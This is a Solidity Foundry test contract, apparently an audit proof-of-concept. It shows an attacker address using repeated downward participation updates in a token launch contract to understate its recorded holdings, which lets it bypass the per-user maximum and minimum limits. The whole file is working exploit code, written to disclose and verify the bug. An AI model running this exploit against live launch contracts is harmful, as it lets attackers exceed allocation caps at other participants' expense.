// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_39_L10b1_r2 is ExhibitHarness {
    bytes32 private constant GROUP_ID = keccak256("L05_GROUP");
    bytes32 private constant USER_ID = keccak256("L05_USER");
    bytes32 private constant PART_1 = keccak256("L05_PART_1");
    bytes32 private constant PART_2 = keccak256("L05_PART_2");
    bytes32 private constant PART_3 = keccak256("L05_PART_3");
    bytes32 private constant PART_4 = keccak256("L05_PART_4");

    address private attacker = address(0xBEEF);

    function _createGroup() private returns (bytes32 groupId) {
        groupId = GROUP_ID;
        // 2 currency units per launch token -> currency deltas differ from token deltas
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 2 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(admin.addr);
        launch.createLaunchGroup(groupId, address(currency), cfg, settings);
        vm.stopPrank();
    }

    function _participate(bytes32 groupId, bytes32 partId, uint256 tokenAmount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: partId,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 currAmt = _getCurrencyAmount(groupId, address(currency), tokenAmount);
        vm.startPrank(attacker);
        currency.approve(address(launch), currAmt);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update(bytes32 groupId, bytes32 prevId, bytes32 newId, uint256 newTokenAmount) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: newTokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        launch.updateParticipation(req, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("broken_invariant", 1);
        _attacker(attacker);
        _measureToken(address(currency));

        bytes32 groupId = _createGroup();

        vm.prank(user1);
        currency.transfer(attacker, 10000 * 10 ** currency.decimals());

        uint256 tok = 10 ** launch.tokenDecimals();

        // Attacker participates with 1000 tokens (pays 2000 currency)
        _participate(groupId, PART_1, 1000 * tok);

        // Downward updates: userTokens is decremented by the CURRENCY refund (200)
        // instead of the token delta (100), understating the token position.
        _update(groupId, PART_1, PART_2, 900 * tok); // userTokens: 1000 -> 800
        _update(groupId, PART_2, PART_3, 800 * tok); // userTokens: 800 -> 600

        // With an understated balance, a second participation passes the per-user
        // max check even though real holdings exceed the cap.
        _participate(groupId, PART_4, 2400 * tok); // check: 600 + 2400 = 3000 <= max

        uint256 realTokens = launch.getParticipationInfo(PART_3).tokenAmount
            + launch.getParticipationInfo(PART_4).tokenAmount;
        uint256 maxPerUser = launch.getLaunchGroupSettings(groupId).maxTokenAmountPerUser;

        assertGt(realTokens, maxPerUser, "maxTokenAmountPerUser bypass failed");

        // Min bypass: another downward update refunds large currency, leaving a
        // participation far below minTokenAmountPerUser while the check passes.
        _update(groupId, PART_3, PART_3, 100 * tok); // refund 1400 currency, userTokens 3000 -> 1600

        uint256 minPerUser = launch.getLaunchGroupSettings(groupId).minTokenAmountPerUser;
        assertLt(launch.getParticipationInfo(PART_3).tokenAmount, minPerUser, "minTokenAmountPerUser bypass failed");

        // Recorded balance no longer matches actual holdings: accounting corrupted.
        uint256 recorded = launch.getUserTokensByLaunchGroup(groupId, USER_ID);
        assertGt(realTokens, recorded, "recorded tokens should understate real holdings");
    }
}
